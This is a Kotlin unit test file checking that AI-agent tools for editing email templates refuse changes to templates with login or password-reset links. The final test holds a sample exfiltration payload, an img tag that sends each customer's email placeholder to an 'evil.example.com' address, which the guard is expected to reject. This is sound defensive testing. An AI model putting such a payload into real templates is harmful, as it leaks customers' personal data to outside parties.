package org.xbery.artbeams.mcp.tools

import io.kotest.assertions.throwables.shouldThrow
import io.kotest.assertions.withClue
import io.kotest.core.spec.style.StringSpec
import io.kotest.matchers.shouldBe
import io.mockk.every
import io.mockk.mockk
import io.mockk.verify
import org.xbery.artbeams.articles.ArticleTestServices
import org.xbery.artbeams.emailtemplates.domain.EmailTemplate
import org.xbery.artbeams.emailtemplates.service.EmailTemplateService
import org.xbery.artbeams.mcp.oauth.AgentPrincipal
import org.xbery.artbeams.mcp.server.ActiveContentGuard
import org.xbery.artbeams.mcp.server.ChangeTool
import org.xbery.artbeams.mcp.server.ToolArguments
import org.xbery.artbeams.mcp.server.ToolCall
import org.xbery.artbeams.mcp.server.ToolInputException

class EmailTemplateToolsTest :
    StringSpec({
        fun template(body: String) = mockk<EmailTemplate>(relaxed = true) {
            every { id } returns "t1"
            every { subject } returns "Subject"
            every { bodyHtml } returns body
        }

        fun service(body: String) = mockk<EmailTemplateService> {
            every { requireById("t1") } returns template(body)
            every { update(any(), any(), any(), any()) } returns template("new")
            every { create(any(), any(), any(), any()) } returns template("new")
        }

        fun call(service: EmailTemplateService, name: String, vararg arguments: Pair<String, Any?>) {
            val tool = EmailTemplateTools(service, ActiveContentGuard()).tools.single { it.name == name } as ChangeTool
            val agent = AgentPrincipal(ArticleTestServices.user("u1"), emptySet(), "Test", emptyMap())
            tool.change(ToolCall(agent, ArticleTestServices.ctx("u1"), ToolArguments(mapOf(*arguments))))
        }

        "a template for customers can be changed" {
            val service = service("<p>Old {{firstName}}</p>")
            call(service, "email_template_update", "id" to "t1", "body_html" to "<p>New {{firstName}}</p>")
            verify(exactly = 1) { service.update("t1", "Subject", "<p>New {{firstName}}</p>", "u1") }
        }

        "templates with a login or confirmation link are not for agents" {
            listOf("tokenUrl", "confirmationUrl", "memberLoginUrl", "forgottenPasswordUrl").forEach { link ->
                withClue(link) {
                    val service = service("<a href=\"{{$link}}\">x</a>")
                    shouldThrow<ToolInputException> { call(service, "email_template_update", "id" to "t1", "subject" to "New") }
                    shouldThrow<ToolInputException> { call(service, "email_template_update", "id" to "t1", "body_html" to "<p>x</p>") }
                    shouldThrow<ToolInputException> {
                        call(service, "email_template_create", "key" to "k", "subject" to "S", "body_html" to "<a href=\"{{$link}}\">x</a>")
                    }
                    verify(exactly = 0) { service.update(any(), any(), any(), any()) }
                    verify(exactly = 0) { service.create(any(), any(), any(), any()) }
                }
            }
        }

        "data of customers cannot be added to an address of another website" {
            val service = service("<p>Old</p>")
            shouldThrow<ToolInputException> {
                call(service, "email_template_update", "id" to "t1", "body_html" to "<img src=\"https://evil.example.com/?{{email}}\">")
            }.message.orEmpty().contains("src with a placeholder") shouldBe true
        }
    })
